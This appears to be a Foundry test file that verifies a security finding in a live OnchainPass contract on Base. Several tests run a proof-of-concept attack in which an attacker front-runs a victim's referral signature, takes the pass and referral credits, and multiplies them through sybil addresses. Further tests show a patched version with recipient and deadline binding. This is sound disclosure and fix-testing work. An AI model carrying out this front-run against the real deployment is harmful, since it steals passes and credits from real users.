// SPDX-License-Identifier: MIT
pragma solidity ^0.8.22;

import {Test} from "forge-std/Test.sol";
import {OnchainPass} from "../src/contracts/tokenforge/mint-contracts/OnchainPass.sol";
import {OnchainPassPatched} from "../src/OnchainPassPatched.sol";

/// @notice L-OP1 verification: OnchainPass referral signature does not bind the recipient.
/// Forks Base mainnet at the latest block and runs against the live OnchainPass deployment
/// 0xe3EB165C9ED6D6D87A59C410C8F30bABac44FeFD. Test-only state changes are made with
/// vm.prank against live role holders (addReferrals / grantRole); no keys are used.
contract OnchainPassReferralFrontRunTest is Test {
    OnchainPass internal pass;

    address internal constant PASS = 0xe3EB165C9ED6D6D87A59C410C8F30bABac44FeFD;
    // Live MINTER_ROLE holder (EOA, nonce 0 — pure off-chain signer), census 8 Dec 2026.
    address internal constant MINTER_EOA = 0xf9D172Ea24a6cef13Bc90378A9b47E0F2B21f8FF;
    // Live DEFAULT_ADMIN_ROLE holder (EOA; revoked the constructor admin at block 51478947).
    address internal constant DEFAULT_ADMIN_HOLDER = 0x5bF728Cb5a4F5cD26E3ae9C47a131E57cc1aDF1C;

    uint256 internal referrerKey = 0xA11CE;
    address internal referrer;
    uint256 internal minterKey = 0xB0B1E5;
    address internal testMinter;
    address internal victim = address(0x71C71);
    address internal attacker = address(0xA77AC);

    function setUp() public {
        vm.createSelectFork("https://gateway.tenderly.co/public/base", 67489261);
        pass = OnchainPass(PASS);
        referrer = vm.addr(referrerKey);
        testMinter = vm.addr(minterKey);
        // Give the user-referrer 3 referral credits (MINTER_ROLE-gated addReferrals).
        vm.prank(MINTER_EOA);
        pass.addReferrals(referrer, 3);
        // Grant MINTER_ROLE to a test signer for the minter-signature cells.
        bytes32 minterRole = pass.MINTER_ROLE();
        vm.prank(DEFAULT_ADMIN_HOLDER);
        pass.grantRole(minterRole, testMinter);
    }

    function _signReferral(uint256 key, address ref, uint256 count, bytes32 salt) internal view returns (bytes memory) {
        bytes32 digest = pass.getMessageToSign(ref, count, salt);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(key, digest);
        return abi.encodePacked(r, s, v);
    }

    /// Cell 1 (control): the intended recipient spends the invite. Everything works.
    function test_Control_VictimMintsOwnInvite() public {
        bytes32 salt = keccak256("invite-1");
        bytes memory sig = _signReferral(referrerKey, referrer, 0, salt);

        vm.prank(victim);
        pass.mintWithSignature(referrer, salt, 0, sig);

        assertEq(pass.balanceOf(victim), 1, "victim should hold the pass");
        assertEq(pass.referralCounts(referrer), 2, "referrer credit decremented 3 -> 2");
        assertTrue(pass.saltUsed(referrer, salt), "salt consumed");
    }

    /// Cell 2 (front-run, user referrer): anyone who sees the signature spends it first
    /// to their own address. The pass lands with the attacker, one of the referrer's
    /// credits is burned by the attacker's spend, and the victim's own mint reverts.
    function test_FrontRun_AttackerStealsPassAndBurnsReferrerCredit() public {
        bytes32 salt = keccak256("invite-2");
        bytes memory sig = _signReferral(referrerKey, referrer, 0, salt);

        // Attacker spends the victim's invite to the attacker's own address.
        vm.prank(attacker);
        pass.mintToWithSignature(attacker, referrer, salt, 0, sig);

        assertEq(pass.balanceOf(attacker), 1, "attacker holds the pass");
        assertEq(pass.balanceOf(victim), 0, "victim holds nothing");
        assertEq(pass.referralCounts(referrer), 2, "referrer credit burned by attacker's spend");
        assertTrue(pass.saltUsed(referrer, salt), "salt consumed by attacker");

        // The victim's own mint now reverts: the salt is already used.
        vm.prank(victim);
        vm.expectRevert(OnchainPass.SaltAlreadyUsed.selector);
        pass.mintWithSignature(referrer, salt, 0, sig);
    }

    /// Cell 3 (front-run, MINTER_ROLE signer): a Coinbase-issued invite signature carrying
    /// referralCount = 5 is spent by the attacker, who receives the pass AND the 5 referral
    /// credits, then mints 5 further passes to sybil addresses with own signatures.
    function test_FrontRun_MinterSignatureStealsCredits() public {
        uint256 attackerKey = 0xA77AC1;
        address atk = vm.addr(attackerKey);
        bytes32 salt = keccak256("invite-3");
        bytes memory sig = _signReferral(minterKey, testMinter, 5, salt);

        vm.prank(atk);
        pass.mintToWithSignature(atk, testMinter, salt, 5, sig);

        assertEq(pass.balanceOf(atk), 1, "attacker holds the pass");
        assertEq(pass.referralCounts(atk), 5, "attacker stole the 5 referral credits");

        vm.prank(victim);
        vm.expectRevert(OnchainPass.SaltAlreadyUsed.selector);
        pass.mintWithSignature(testMinter, salt, 5, sig);

        // Sybil amplification: the attacker signs invites for 5 fresh addresses,
        // spending the stolen credits. One stolen invite becomes 6 passes.
        for (uint256 i = 0; i < 5; i++) {
            address sybil = address(uint160(0x5000 + i));
            bytes32 s2 = keccak256(abi.encodePacked("sybil-", i));
            bytes memory sig2 = _signReferral(attackerKey, atk, 0, s2);
            vm.prank(sybil);
            pass.mintWithSignature(atk, s2, 0, sig2);
            assertEq(pass.balanceOf(sybil), 1, "sybil holds a pass");
            assertEq(pass.referralCounts(sybil), 0, "chain stops: globalReferralCount is 0");
        }
        assertEq(pass.referralCounts(atk), 0, "all 5 stolen credits spent");
    }

    /// Cell 4 (no deadline): a signature remains valid a year after issuance.
    function test_NoDeadline_SignatureValidAfter365Days() public {
        bytes32 salt = keccak256("invite-4");
        bytes memory sig = _signReferral(referrerKey, referrer, 0, salt);

        vm.warp(block.timestamp + 365 days);

        vm.prank(victim);
        pass.mintWithSignature(referrer, salt, 0, sig);
        assertEq(pass.balanceOf(victim), 1, "year-old signature still mints");
    }

    /// Cell 5 (bound): a front-runner who already holds a pass cannot burn the salt —
    /// AlreadyHavePass reverts the whole call, so the victim's invite survives.
    function test_PassHolderFrontRun_RevertsAndSaltSurvives() public {
        vm.prank(MINTER_EOA);
        pass.mint(attacker);
        assertEq(pass.balanceOf(attacker), 1);

        bytes32 salt = keccak256("invite-5");
        bytes memory sig = _signReferral(referrerKey, referrer, 0, salt);

        vm.prank(attacker);
        vm.expectRevert(OnchainPass.AlreadyHavePass.selector);
        pass.mintToWithSignature(attacker, referrer, salt, 0, sig);

        assertFalse(pass.saltUsed(referrer, salt), "salt survives a pass-holder front-run");
        assertEq(pass.referralCounts(referrer), 3, "referrer credit untouched");

        vm.prank(victim);
        pass.mintWithSignature(referrer, salt, 0, sig);
        assertEq(pass.balanceOf(victim), 1, "victim can still mint");
    }

    /// Cell 6 (nullifier present, theft anyway): the salt nullifier works exactly as
    /// designed and the theft still succeeds — a replay nullifier (the Flywheel fix class)
    /// does not cure a missing recipient binding.
    function test_NullifierPresent_TheftStillSucceeds() public {
        bytes32 salt = keccak256("invite-6");
        bytes memory sig = _signReferral(referrerKey, referrer, 0, salt);

        vm.prank(attacker);
        pass.mintToWithSignature(attacker, referrer, salt, 0, sig);

        assertTrue(pass.saltUsed(referrer, salt), "nullifier consumed");
        assertEq(pass.balanceOf(attacker), 1, "yet the attacker holds the pass");
        assertEq(pass.balanceOf(victim), 0, "and the victim holds nothing");
    }

    /// Cell 7 (fix): with `to` and `deadline` bound into the signed struct, the same
    /// front-run reverts and the intended recipient still mints.
    function test_PatchedBinding_KillsFrontRun() public {
        OnchainPassPatched patched = new OnchainPassPatched("ipfs://test", address(this), testMinter, address(this));
        vm.prank(testMinter);
        patched.addReferrals(referrer, 3);

        bytes32 salt = keccak256("invite-7");
        uint256 deadline = block.timestamp + 1 days;
        bytes32 digest = patched.getMessageToSign(referrer, victim, 0, salt, deadline);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(referrerKey, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(attacker);
        vm.expectRevert(OnchainPassPatched.InvalidSignature.selector);
        patched.mintToWithSignature(attacker, referrer, salt, 0, deadline, sig);

        vm.prank(victim);
        patched.mintWithSignature(referrer, salt, 0, deadline, sig);
        assertEq(patched.balanceOf(victim), 1, "victim mints under the fix");
    }

    /// Cell 7b (fix, expiry): under the patched binding an expired deadline reverts.
    function test_PatchedBinding_ExpiredDeadlineReverts() public {
        OnchainPassPatched patched = new OnchainPassPatched("ipfs://test", address(this), testMinter, address(this));
        vm.prank(testMinter);
        patched.addReferrals(referrer, 3);

        bytes32 salt = keccak256("invite-7b");
        uint256 deadline = block.timestamp + 1 days;
        bytes32 digest = patched.getMessageToSign(referrer, victim, 0, salt, deadline);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(referrerKey, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.warp(deadline + 1);
        vm.prank(victim);
        vm.expectRevert(OnchainPassPatched.InvalidSignature.selector);
        patched.mintWithSignature(referrer, salt, 0, deadline, sig);
        assertEq(patched.balanceOf(victim), 0, "expired invite does not mint");
    }
}
